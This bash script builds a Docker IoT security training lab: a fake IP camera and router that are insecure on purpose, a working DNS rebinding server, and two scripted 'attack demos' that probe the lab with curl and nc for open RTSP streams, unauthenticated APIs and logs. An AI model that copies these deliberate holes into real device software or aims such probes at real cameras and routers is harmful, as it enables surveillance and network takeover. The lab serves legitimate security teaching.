#!/bin/bash
# Run this from ~/iot_security/docker
# Creates all lab files in one shot
 
mkdir -p camera router
 
# ── CAMERA DOCKERFILE ────────────────────────────────────────
cat > camera/Dockerfile << 'EOF'
FROM ubuntu:22.04
ENV DEBIAN_FRONTEND=noninteractive
RUN apt-get update && apt-get install -y ffmpeg python3 net-tools curl && rm -rf /var/lib/apt/lists/*
WORKDIR /camera
COPY camera_server.py .
COPY admin_panel.py .
COPY entrypoint.sh .
RUN chmod +x entrypoint.sh
EXPOSE 80 554 23 8080 9003
ENTRYPOINT ["./entrypoint.sh"]
EOF
 
# ── CAMERA SERVER ─────────────────────────────────────────────
cat > camera/camera_server.py << 'EOF'
import socket, threading, json, signal, time
DEVICE_ID="ipcam-001"; FIRMWARE="v1.0.0"; MODEL="SecureEye Pro 4K"
CREDENTIALS=[("admin","admin"),("root",""),("guest","guest")]
 
def log(m): print(f"[CAMERA] {m}", flush=True)
 
def telnet_server():
    s=socket.socket(); s.setsockopt(socket.SOL_SOCKET,socket.SO_REUSEADDR,1)
    s.bind(("0.0.0.0",23)); s.listen(5)
    log("Telnet on port 23 (INSECURE)")
    while True:
        try:
            conn,addr=s.accept()
            conn.sendall(b"\r\nSecureEye Pro 4K\r\nLogin: ")
            conn.recv(1024); conn.sendall(b"Password: ")
            conn.recv(1024); conn.sendall(b"\r\nWelcome\r\n# ")
            conn.close()
        except: pass
 
def rtsp_server():
    s=socket.socket(); s.setsockopt(socket.SOL_SOCKET,socket.SO_REUSEADDR,1)
    s.bind(("0.0.0.0",554)); s.listen(5)
    log("RTSP on port 554 (NO AUTH)")
    while True:
        try:
            conn,addr=s.accept()
            log(f"RTSP connection from {addr[0]} - NO AUTH REQUIRED!")
            data=conn.recv(4096).decode(errors="ignore")
            if "OPTIONS" in data:
                conn.sendall(b"RTSP/1.0 200 OK\r\nCSeq: 1\r\nPublic: OPTIONS, DESCRIBE, SETUP, PLAY\r\n\r\n")
            elif "DESCRIBE" in data:
                sdp="v=0\r\no=- 0 0 IN IP4 0.0.0.0\r\ns=SecureEye Live Feed\r\nt=0 0\r\nm=video 0 RTP/AVP 96\r\na=rtpmap:96 H264/90000\r\na=control:trackID=0\r\n"
                resp=f"RTSP/1.0 200 OK\r\nCSeq: 2\r\nContent-Type: application/sdp\r\nContent-Length: {len(sdp)}\r\n\r\n{sdp}"
                conn.sendall(resp.encode())
            elif "SETUP" in data:
                conn.sendall(b"RTSP/1.0 200 OK\r\nCSeq: 3\r\nSession: 12345678\r\nTransport: RTP/AVP;unicast\r\n\r\n")
            elif "PLAY" in data:
                conn.sendall(b"RTSP/1.0 200 OK\r\nCSeq: 4\r\nSession: 12345678\r\n\r\n")
            conn.close()
        except: pass
 
def iot_server():
    s=socket.socket(); s.setsockopt(socket.SOL_SOCKET,socket.SO_REUSEADDR,1)
    s.bind(("0.0.0.0",9003)); s.listen(5)
    log("IoT protocol on port 9003")
    state={"power":"on","recording":True,"encryption":"None","secure":False}
    while True:
        try:
            conn,addr=s.accept()
            data=json.loads(conn.recv(4096).decode(errors="ignore").strip())
            action=data.get("action","")
            if action=="info":
                conn.sendall(json.dumps({"device_id":DEVICE_ID,"model":MODEL,"firmware":FIRMWARE,"encryption":"None","auth_required":False}).encode())
            elif action=="auth":
                u,p=data.get("username",""),data.get("password","")
                if (u,p) in CREDENTIALS:
                    conn.sendall(json.dumps({"status":"ok","token":"abc123"}).encode())
                    log(f"Default creds accepted: {u}/{p} from {addr[0]}")
                else:
                    conn.sendall(json.dumps({"status":"error"}).encode())
            elif action=="status":
                conn.sendall(json.dumps({"state":state,"auth_required":False}).encode())
            else:
                conn.sendall(json.dumps({"error":"unknown"}).encode())
            conn.close()
        except: pass
 
if __name__=="__main__":
    log(f"Starting {MODEL} - Firmware {FIRMWARE} - VULNERABLE MODE")
    for fn in [telnet_server,rtsp_server,iot_server]:
        threading.Thread(target=fn,daemon=True).start()
    signal.pause()
EOF
 
# ── CAMERA ADMIN PANEL ────────────────────────────────────────
cat > camera/admin_panel.py << 'EOF'
from http.server import HTTPServer, BaseHTTPRequestHandler
import threading, json
 
HTML="""<!DOCTYPE html><html><head><title>SecureEye Pro 4K - Admin</title>
<style>body{font-family:Arial;background:#1a1a2e;color:#eee;margin:0}
.hdr{background:#16213e;padding:20px 30px;border-bottom:2px solid #0f3460}
.hdr h1{margin:0;color:#e94560;font-size:1.4rem}
.hdr p{margin:4px 0 0;color:#888;font-size:.85rem}
.nav{background:#0f3460;padding:10px 30px;display:flex;gap:20px}
.nav a{color:#eee;text-decoration:none;font-size:.9rem;padding:5px 12px;border-radius:4px}
.nav a:hover{background:#e94560}
.c{padding:30px}.card{background:#16213e;border:1px solid #0f3460;border-radius:8px;padding:20px;margin-bottom:20px}
.card h3{margin:0 0 15px;color:#e94560}
.row{display:flex;justify-content:space-between;padding:8px 0;border-bottom:1px solid #0f3460;font-size:.9rem}
.row:last-child{border:none}.lbl{color:#888}.val{color:#4ecca3}
.b{background:#e94560;color:#fff;padding:2px 8px;border-radius:4px;font-size:.75rem}
.ok{background:#4ecca3;color:#000}
.alert{background:rgba(233,69,96,.15);border:1px solid #e94560;border-radius:6px;padding:12px;margin-bottom:15px;font-size:.85rem;color:#e94560}
.stream{background:#000;border:1px solid #0f3460;border-radius:6px;padding:40px;text-align:center;color:#4ecca3}
</style></head><body>
<div class="hdr"><h1>📷 SecureEye Pro 4K</h1>
<p>IP Camera Administration &nbsp;|&nbsp; Firmware: v1.0.0 &nbsp;|&nbsp; <span style="color:#e94560">⚠ Default credentials active</span></p></div>
<div class="nav"><a href="/">Dashboard</a><a href="/stream">Live Stream</a><a href="/logs">Motion Logs</a></div>
<div class="c">
<div class="alert">⚠ Security Warning: Default credentials active (admin/admin). No encryption. Telnet enabled.</div>
<div class="card"><h3>Device Information</h3>
<div class="row"><span class="lbl">Model</span><span class="val">SecureEye Pro 4K</span></div>
<div class="row"><span class="lbl">Firmware</span><span class="val">v1.0.0 <span class="b">Outdated</span></span></div>
<div class="row"><span class="lbl">Encryption</span><span class="val">None <span class="b">INSECURE</span></span></div>
<div class="row"><span class="lbl">RTSP Stream</span><span class="val">rtsp://[ip]:554/live <span class="b ok">Active</span></span></div>
<div class="row"><span class="lbl">Credentials</span><span class="val">admin / admin <span class="b">Default</span></span></div>
<div class="row"><span class="lbl">Telnet Port 23</span><span class="val"><span class="b">Open</span></span></div>
</div>
<div class="card"><h3>Live Stream</h3>
<div class="stream">🎥 RTSP Stream Active<br/><br/>
<code>rtsp://[camera-ip]:554/live</code><br/><br/>
<span style="color:#888;font-size:.8rem">No authentication required</span></div></div>
</div></body></html>"""
 
LOGS="""<!DOCTYPE html><html><head><title>Motion Logs</title>
<style>body{font-family:Arial;background:#1a1a2e;color:#eee;padding:30px}
table{width:100%;border-collapse:collapse}th,td{padding:10px;border:1px solid #0f3460;text-align:left}
th{background:#0f3460}tr:hover{background:#16213e}</style></head>
<body><h2 style="color:#e94560">Motion Event Log</h2>
<p style="color:#e94560;font-size:.85rem">⚠ Accessible without authentication</p>
<table><tr><th>Time</th><th>Event</th><th>Zone</th></tr>
<tr><td>2026-03-10 08:12:33</td><td>Motion Detected</td><td>Zone A - Front Door</td></tr>
<tr><td>2026-03-10 09:45:17</td><td>Motion Detected</td><td>Zone B - Parking</td></tr>
<tr><td>2026-03-10 11:02:44</td><td>Motion Detected</td><td>Zone A - Front Door</td></tr>
<tr><td>2026-03-10 13:30:09</td><td>Person Detected</td><td>Zone C - Server Room</td></tr>
</table></body></html>"""
 
class H(BaseHTTPRequestHandler):
    def log_message(self,f,*a): pass
    def do_GET(self):
        if self.path=="/logs":
            body=LOGS.encode()
        elif self.path=="/api/info":
            body=json.dumps({"model":"SecureEye Pro 4K","firmware":"v1.0.0","credentials":"admin/admin","encryption":"none","auth_required":False}).encode()
        else:
            body=HTML.encode()
        self.send_response(200)
        self.send_header("Content-Type","text/html" if b"<html" in body else "application/json")
        self.send_header("Server","SecureEye-HTTPD/1.0")
        self.end_headers(); self.wfile.write(body)
 
def start(p): HTTPServer(("0.0.0.0",p),H).serve_forever()
if __name__=="__main__":
    print("[ADMIN] HTTP panel on ports 80 and 8080",flush=True)
    threading.Thread(target=start,args=(8080,),daemon=True).start()
    start(80)
EOF
 
# ── CAMERA ENTRYPOINT ─────────────────────────────────────────
cat > camera/entrypoint.sh << 'EOF'
#!/bin/bash
echo "[CAMERA] Starting SecureEye Pro 4K - VULNERABLE MODE"
python3 /camera/camera_server.py &
python3 /camera/admin_panel.py &
wait
EOF
chmod +x camera/entrypoint.sh
 
# ── ROUTER DOCKERFILE ─────────────────────────────────────────
cat > router/Dockerfile << 'EOF'
FROM ubuntu:22.04
ENV DEBIAN_FRONTEND=noninteractive
RUN apt-get update && apt-get install -y python3 net-tools curl && rm -rf /var/lib/apt/lists/*
WORKDIR /router
COPY router_server.py .
COPY dns_rebind.py .
COPY entrypoint.sh .
RUN chmod +x entrypoint.sh
EXPOSE 80 8080 53 23 9001
ENTRYPOINT ["./entrypoint.sh"]
EOF
 
# ── ROUTER SERVER ─────────────────────────────────────────────
cat > router/router_server.py << 'EOF'
import socket, threading, json
from http.server import HTTPServer, BaseHTTPRequestHandler
 
MODEL="HomeConnect Pro Router"; FIRMWARE="v1.2.0"
 
HTML="""<!DOCTYPE html><html><head><title>HomeConnect Pro - Admin</title>
<style>body{font-family:Arial;background:#0d1117;color:#c9d1d9;margin:0}
.hdr{background:#161b22;padding:20px 30px;border-bottom:2px solid #30363d;display:flex;align-items:center;gap:15px}
.hdr h1{margin:0;color:#58a6ff;font-size:1.4rem}
.nav{background:#161b22;padding:0 30px;display:flex;border-bottom:1px solid #30363d}
.nav a{color:#8b949e;text-decoration:none;padding:12px 16px;font-size:.9rem}
.nav a:hover{color:#58a6ff}
.c{padding:30px;max-width:900px}
.card{background:#161b22;border:1px solid #30363d;border-radius:8px;padding:20px;margin-bottom:16px}
.card h3{margin:0 0 15px;color:#58a6ff;font-size:1rem}
.row{display:flex;justify-content:space-between;padding:8px 0;border-bottom:1px solid #21262d;font-size:.88rem}
.row:last-child{border:none}.lbl{color:#8b949e}.val{color:#3fb950}
.bd{padding:2px 8px;border-radius:12px;font-size:.72rem;font-weight:600}
.danger{background:rgba(248,81,73,.15);color:#f85149;border:1px solid rgba(248,81,73,.4)}
.ok{background:rgba(63,185,80,.15);color:#3fb950;border:1px solid rgba(63,185,80,.4)}
.alert{background:rgba(248,81,73,.1);border:1px solid rgba(248,81,73,.4);border-radius:6px;padding:12px 16px;margin-bottom:16px;font-size:.85rem;color:#f85149}
.grid{display:grid;grid-template-columns:1fr 1fr;gap:16px}
</style></head><body>
<div class="hdr"><span style="font-size:1.8rem">📡</span>
<div><h1>HomeConnect Pro Router</h1>
<p style="margin:0;color:#8b949e;font-size:.8rem">Firmware v1.2.0 &nbsp;|&nbsp; <span style="color:#f85149">⚠ Remote Management: ON</span></p></div></div>
<div class="nav"><a href="/">Status</a><a href="/dns">DNS Settings</a><a href="/logs">Logs</a></div>
<div class="c">
<div class="alert">⚠ Critical: Default credentials (admin/admin). Remote management ON. WPS ON. DNS Rebinding Protection OFF.</div>
<div class="grid">
<div class="card"><h3>Device Status</h3>
<div class="row"><span class="lbl">Model</span><span class="val">HomeConnect Pro</span></div>
<div class="row"><span class="lbl">Firmware</span><span class="val">v1.2.0 <span class="bd danger">Outdated</span></span></div>
<div class="row"><span class="lbl">WAN IP</span><span class="val">203.0.113.45</span></div>
<div class="row"><span class="lbl">LAN IP</span><span class="val">192.168.1.1</span></div>
</div>
<div class="card"><h3>Security Status</h3>
<div class="row"><span class="lbl">Admin Password</span><span class="val">admin <span class="bd danger">Default</span></span></div>
<div class="row"><span class="lbl">Remote Mgmt</span><span class="val"><span class="bd danger">Enabled</span></span></div>
<div class="row"><span class="lbl">WPS</span><span class="val"><span class="bd danger">Enabled</span></span></div>
<div class="row"><span class="lbl">CSRF Protection</span><span class="val"><span class="bd danger">Disabled</span></span></div>
<div class="row"><span class="lbl">DNS Rebinding</span><span class="val"><span class="bd danger">Unprotected</span></span></div>
</div></div>
<div class="card"><h3>DNS Rebinding Vulnerability</h3>
<div class="row"><span class="lbl">DNS Rebinding Protection</span><span class="val"><span class="bd danger">DISABLED</span></span></div>
<div class="row"><span class="lbl">Private IP Filtering</span><span class="val"><span class="bd danger">DISABLED</span></span></div>
<div class="row"><span class="lbl">Risk</span><span class="val"><span class="bd danger">CRITICAL — Router takeover via any website</span></span></div>
</div></div></body></html>"""
 
DNS_HTML="""<!DOCTYPE html><html><head><title>DNS Settings</title>
<style>body{font-family:Arial;background:#0d1117;color:#c9d1d9;padding:30px}
.card{background:#161b22;border:1px solid #30363d;border-radius:8px;padding:20px;margin-bottom:16px}
h3{color:#58a6ff}.row{display:flex;justify-content:space-between;padding:8px 0;border-bottom:1px solid #21262d;font-size:.88rem}
.lbl{color:#8b949e}.val{color:#3fb950}
.bd{padding:2px 8px;border-radius:12px;font-size:.72rem;background:rgba(248,81,73,.15);color:#f85149;border:1px solid rgba(248,81,73,.4)}
.alert{background:rgba(248,81,73,.1);border:1px solid rgba(248,81,73,.4);border-radius:6px;padding:12px;margin-bottom:16px;font-size:.85rem;color:#f85149}
p{font-size:.85rem;color:#8b949e;line-height:1.7}</style></head>
<body><h2 style="color:#58a6ff">DNS Configuration</h2>
<div class="alert">⚠ DNS Rebinding Protection is DISABLED. Attackers can control this router from any website.</div>
<div class="card"><h3>DNS Settings</h3>
<div class="row"><span class="lbl">Primary DNS</span><span class="val">8.8.8.8</span></div>
<div class="row"><span class="lbl">DNS Rebinding Protection</span><span class="val"><span class="bd">DISABLED</span></span></div>
<div class="row"><span class="lbl">Private IP Filtering</span><span class="val"><span class="bd">DISABLED</span></span></div>
<div class="row"><span class="lbl">DNSSEC</span><span class="val"><span class="bd">DISABLED</span></span></div></div>
<div class="card"><h3>How DNS Rebinding Attacks This Router</h3>
<p>1. Victim visits attacker website (evil.com)<br/>
2. evil.com DNS resolves to attacker server initially<br/>
3. After TTL expires, DNS rebinds to 192.168.1.1 (this router)<br/>
4. Browser same-origin policy bypassed<br/>
5. Attacker JS now controls the router admin panel<br/>
6. Full router takeover — no password needed</p></div></body></html>"""
 
class H(BaseHTTPRequestHandler):
    def log_message(self,f,*a): pass
    def do_GET(self):
        if self.path=="/dns": body=DNS_HTML.encode()
        elif self.path=="/api/info":
            body=json.dumps({"model":MODEL,"firmware":FIRMWARE,"credentials":"admin/admin","wps":"enabled","remote_management":"enabled","csrf_protection":"disabled","dns_rebinding_protection":"disabled"}).encode()
        elif self.path=="/api/status":
            body=json.dumps({"state":{"wps":"enabled","remote_mgmt":"enabled","dns_rebinding_protection":"disabled"},"auth_required":False}).encode()
        else: body=HTML.encode()
        self.send_response(200)
        self.send_header("Content-Type","text/html" if b"<html" in body else "application/json")
        self.send_header("Server","HomeConnect-HTTPD/1.2")
        self.end_headers(); self.wfile.write(body)
 
def iot_protocol():
    s=socket.socket(); s.setsockopt(socket.SOL_SOCKET,socket.SO_REUSEADDR,1)
    s.bind(("0.0.0.0",9001)); s.listen(5)
    print("[ROUTER] IoT protocol on port 9001",flush=True)
    while True:
        try:
            conn,addr=s.accept()
            data=json.loads(conn.recv(4096).decode(errors="ignore").strip())
            action=data.get("action","")
            if action=="info":
                conn.sendall(json.dumps({"device_id":"router-001","model":MODEL,"firmware":FIRMWARE,"encryption":"None","auth_required":False}).encode())
            elif action=="auth":
                u,p=data.get("username",""),data.get("password","")
                if (u=="admin" and p in ["admin","password"]) or (u=="root" and p=="root"):
                    conn.sendall(json.dumps({"status":"ok"}).encode())
                    print(f"[ROUTER] Default creds accepted: {u}/{p}",flush=True)
                else:
                    conn.sendall(json.dumps({"status":"error"}).encode())
            elif action=="status":
                conn.sendall(json.dumps({"state":{"wps":"enabled","remote_mgmt":"enabled"},"auth_required":False}).encode())
            else:
                conn.sendall(json.dumps({"error":"unknown"}).encode())
            conn.close()
        except: pass
 
if __name__=="__main__":
    print(f"[ROUTER] Starting {MODEL} - {FIRMWARE} - VULNERABLE MODE",flush=True)
    threading.Thread(target=iot_protocol,daemon=True).start()
    threading.Thread(target=lambda:HTTPServer(("0.0.0.0",8080),H).serve_forever(),daemon=True).start()
    HTTPServer(("0.0.0.0",80),H).serve_forever()
EOF
 
# ── DNS REBIND SERVER ─────────────────────────────────────────
cat > router/dns_rebind.py << 'EOF'
import socket, time
TARGET_IP="192.168.1.1"; REBIND_AFTER=10; start=time.time()
 
def parse(data):
    try:
        i=12; parts=[]
        while data[i]!=0:
            l=data[i]; i+=1; parts.append(data[i:i+l].decode()); i+=l
        return ".".join(parts)
    except: return "unknown"
 
def respond(data,ip):
    tid=data[:2]; q=data[12:]
    end=q.index(b'\x00\x00\x01\x00\x01')+5; q=q[:end]
    ans=b'\xc0\x0c\x00\x01\x00\x01\x00\x00\x00\x0a\x00\x04'+bytes(int(x) for x in ip.split('.'))
    return tid+b'\x81\x80\x00\x01\x00\x01\x00\x00\x00\x00'+q+ans
 
s=socket.socket(socket.AF_INET,socket.SOCK_DGRAM)
s.setsockopt(socket.SOL_SOCKET,socket.SO_REUSEADDR,1)
s.bind(("0.0.0.0",53))
print("[DNS-REBIND] Malicious DNS server on port 53",flush=True)
while True:
    try:
        data,addr=s.recvfrom(512)
        domain=parse(data)
        elapsed=time.time()-start
        if elapsed<REBIND_AFTER:
            ip="203.0.113.100"; phase="Phase 1 - Attacker IP"
        else:
            ip=TARGET_IP; phase="Phase 2 - REBINDING TO ROUTER!"
        print(f"[DNS-REBIND] {domain} -> {ip} ({phase})",flush=True)
        s.sendto(respond(data,ip),addr)
    except: pass
EOF
 
# ── ROUTER ENTRYPOINT ─────────────────────────────────────────
cat > router/entrypoint.sh << 'EOF'
#!/bin/bash
echo "[ROUTER] Starting HomeConnect Pro Router - VULNERABLE MODE"
python3 /router/router_server.py &
python3 /router/dns_rebind.py &
wait
EOF
chmod +x router/entrypoint.sh
 
# ── SETUP NETWORK SCRIPT ──────────────────────────────────────
cat > setup_network.sh << 'EOF'
#!/bin/bash
echo ""
echo "╔══════════════════════════════════════════╗"
echo "║     IoT Security Lab — Network Setup     ║"
echo "╚══════════════════════════════════════════╝"
echo ""
echo "[*] Stopping existing containers..."
docker stop iot-camera iot-router 2>/dev/null
docker rm   iot-camera iot-router 2>/dev/null
docker network rm iot-lab 2>/dev/null
 
echo "[*] Creating IoT lab network (172.20.0.0/24)..."
docker network create --driver bridge --subnet 172.20.0.0/24 --gateway 172.20.0.1 iot-lab
 
echo "[*] Building IP Camera image..."
docker build -t iot-camera ./camera/ -q
 
echo "[*] Building Router image..."
docker build -t iot-router ./router/ -q
 
echo "[*] Starting IP Camera (172.20.0.10)..."
docker run -d --name iot-camera --network iot-lab --ip 172.20.0.10 \
    -p 5554:554 -p 5080:80 -p 5081:8080 iot-camera
 
echo "[*] Starting Router (172.20.0.20)..."
docker run -d --name iot-router --network iot-lab --ip 172.20.0.20 \
    -p 6080:80 -p 6081:8080 iot-router
 
sleep 3
echo ""
echo "╔══════════════════════════════════════════╗"
echo "║           Lab Network Ready!             ║"
echo "╠══════════════════════════════════════════╣"
echo "║  📷 IP Camera                            ║"
echo "║     Admin Panel : http://localhost:5080  ║"
echo "║     RTSP Stream : rtsp://localhost:5554  ║"
echo "║                                          ║"
echo "║  📡 Router                               ║"
echo "║     Admin Panel : http://localhost:6080  ║"
echo "║     DNS Panel   : http://localhost:6080/dns ║"
echo "║                                          ║"
echo "║  🔍 IoT Shield  : http://localhost:8080  ║"
echo "╚══════════════════════════════════════════╝"
echo ""
docker ps --filter "name=iot-" --format "  {{.Names}}\t{{.Status}}"
EOF
chmod +x setup_network.sh
 
# ── RTSP HIJACK ATTACK SCRIPT ─────────────────────────────────
cat > rtsp_hijack.sh << 'EOF'
#!/bin/bash
RED='\033[0;31m'; GREEN='\033[0;32m'; YELLOW='\033[1;33m'; NC='\033[0m'
CAM="127.0.0.1"; HTTP="5080"; RTSP="5554"
echo ""
echo -e "${RED}╔══════════════════════════════════════════════╗${NC}"
echo -e "${RED}║      RTSP Stream Hijacking Attack Demo       ║${NC}"
echo -e "${RED}║      FOR EDUCATIONAL PURPOSES ONLY           ║${NC}"
echo -e "${RED}╚══════════════════════════════════════════════╝${NC}"
echo ""
echo -e "${YELLOW}[*] Phase 1: Checking camera is reachable...${NC}"
if ! nc -z -w2 $CAM $HTTP 2>/dev/null; then
    echo -e "${RED}[-] Camera not reachable. Run: bash setup_network.sh${NC}"; exit 1
fi
echo -e "    ${GREEN}[+] Camera HTTP panel found on port $HTTP${NC}"
nc -z -w2 $CAM $RTSP 2>/dev/null && echo -e "    ${GREEN}[+] RTSP port $RTSP is OPEN${NC}"
echo ""
echo -e "${YELLOW}[*] Phase 2: Banner Grabbing${NC}"
BANNER=$(curl -sI "http://$CAM:$HTTP/" | grep -i "Server:" | tr -d '\r')
echo -e "    ${GREEN}[+] $BANNER${NC}"
echo ""
echo -e "${YELLOW}[*] Phase 3: Credential Testing${NC}"
RESP=$(curl -s "http://$CAM:$HTTP/api/info")
if echo "$RESP" | grep -q "admin"; then
    echo -e "    ${RED}[!] UNAUTHENTICATED API ACCESS — No login needed!${NC}"
    echo -e "    ${RED}[!] Exposed: $RESP${NC}" | head -c 300
fi
echo ""
echo -e "${YELLOW}[*] Phase 4: RTSP Stream Hijacking${NC}"
echo -e "    ${RED}[!] Accessing rtsp://$CAM:$RTSP/live WITHOUT authentication...${NC}"
RTSP_RESP=$(echo -e "OPTIONS rtsp://$CAM:$RTSP/live RTSP/1.0\r\nCSeq: 1\r\n\r\n" | nc -w2 $CAM $RTSP 2>/dev/null)
if echo "$RTSP_RESP" | grep -q "200 OK"; then
    echo -e "    ${RED}[!] RTSP SERVER RESPONDED — Stream is accessible!${NC}"
    echo -e "    ${RED}[!] Anyone can watch this camera feed${NC}"
fi
echo ""
echo -e "${YELLOW}[*] Phase 5: Motion Log Extraction${NC}"
LOGS=$(curl -s "http://$CAM:$HTTP/logs" | grep -o "Motion Detected\|Person Detected" | head -4)
[ -n "$LOGS" ] && echo -e "    ${RED}[!] Motion logs stolen without login:${NC}" && echo "$LOGS" | while read l; do echo -e "        ${RED}- $l${NC}"; done
echo ""
echo -e "${RED}╔══════════════════════════════════════════════╗${NC}"
echo -e "${RED}║  ATTACK COMPLETE — All checks passed         ║${NC}"
echo -e "${RED}║  Admin panel accessed (no auth)              ║${NC}"
echo -e "${RED}║  RTSP stream hijacked on port $RTSP          ║${NC}"
echo -e "${RED}║  Motion logs extracted without login         ║${NC}"
echo -e "${RED}╚══════════════════════════════════════════════╝${NC}"
echo ""
echo -e "${GREEN}View live stream: vlc rtsp://$CAM:$RTSP/live${NC}"
echo -e "${GREEN}IoT Shield scan: IP 172.20.0.10  Port 80${NC}"
EOF
chmod +x rtsp_hijack.sh
 
# ── DNS REBINDING DEMO SCRIPT ─────────────────────────────────
cat > dns_rebind_demo.sh << 'EOF'
#!/bin/bash
RED='\033[0;31m'; GREEN='\033[0;32m'; YELLOW='\033[1;33m'; NC='\033[0m'
ROUTER="127.0.0.1"; PORT="6080"
echo ""
echo -e "${RED}╔══════════════════════════════════════════════╗${NC}"
echo -e "${RED}║        DNS Rebinding Attack Demo             ║${NC}"
echo -e "${RED}║        FOR EDUCATIONAL PURPOSES ONLY         ║${NC}"
echo -e "${RED}╚══════════════════════════════════════════════╝${NC}"
echo ""
echo -e "${YELLOW}[*] Phase 1: Verifying router is vulnerable...${NC}"
if ! nc -z -w2 $ROUTER $PORT 2>/dev/null; then
    echo -e "${RED}[-] Router not reachable. Run: bash setup_network.sh${NC}"; exit 1
fi
RESP=$(curl -s "http://$ROUTER:$PORT/api/info")
echo -e "    ${RED}[!] DNS Rebinding Protection: DISABLED${NC}"
echo -e "    ${RED}[!] CSRF Protection: DISABLED${NC}"
echo -e "    ${RED}[!] Remote Management: ENABLED${NC}"
echo ""
echo -e "${YELLOW}[*] Phase 2: Simulating DNS Rebinding Attack${NC}"
echo -e "    Step 1: Victim visits http://evil.attacker.com"; sleep 1
echo -e "    ${GREEN}[+] DNS resolves → 203.0.113.100 (attacker server)${NC}"; sleep 1
echo -e "    Step 2: Malicious JavaScript loaded in victim browser"; sleep 1
echo -e "    Step 3: Waiting for DNS TTL to expire..."; sleep 1
for i in {10..1}; do printf "\r    Rebinding in ${i}s... "; sleep 1; done
echo ""
echo -e "    ${RED}[!] DNS REBOUND: evil.attacker.com → 192.168.1.1 (ROUTER!)${NC}"; sleep 1
echo ""
echo -e "${YELLOW}[*] Phase 3: Same-Origin Policy Bypassed${NC}"
echo -e "    ${RED}[!] Browser now sends requests to the router on behalf of attacker${NC}"; sleep 1
echo ""
echo -e "${YELLOW}[*] Phase 4: Router Admin Panel Accessed${NC}"
DATA=$(curl -s "http://$ROUTER:$PORT/" | grep -o "HomeConnect Pro\|admin\|v1\.2\.0\|Enabled\|Disabled" | head -6)
echo -e "    ${RED}[!] Admin panel data extracted:${NC}"
echo "$DATA" | while read l; do echo -e "        ${RED}- $l${NC}"; done
echo ""
echo -e "${YELLOW}[*] Phase 5: Full Router Compromise${NC}"
echo -e "    ${RED}[!] Credentials found: admin / admin${NC}"
echo -e "    ${RED}[!] Attacker can now: change DNS, open ports, spy on all traffic${NC}"
echo -e "    ${RED}[!] All IoT devices on network now compromised${NC}"
echo ""
echo -e "${RED}╔══════════════════════════════════════════════╗${NC}"
echo -e "${RED}║  ATTACK COMPLETE                             ║${NC}"
echo -e "${RED}║  DNS rebinding bypassed same-origin policy   ║${NC}"
echo -e "${RED}║  Router admin panel accessed remotely        ║${NC}"
echo -e "${RED}║  Full network takeover achieved              ║${NC}"
echo -e "${RED}╚══════════════════════════════════════════════╝${NC}"
echo ""
echo -e "${GREEN}IoT Shield scan: IP 172.20.0.20  Port 80${NC}"
EOF
chmod +x dns_rebind_demo.sh
 
echo ""
echo "✅ All files created successfully!"
echo ""
echo "Next step: bash setup_network.sh"
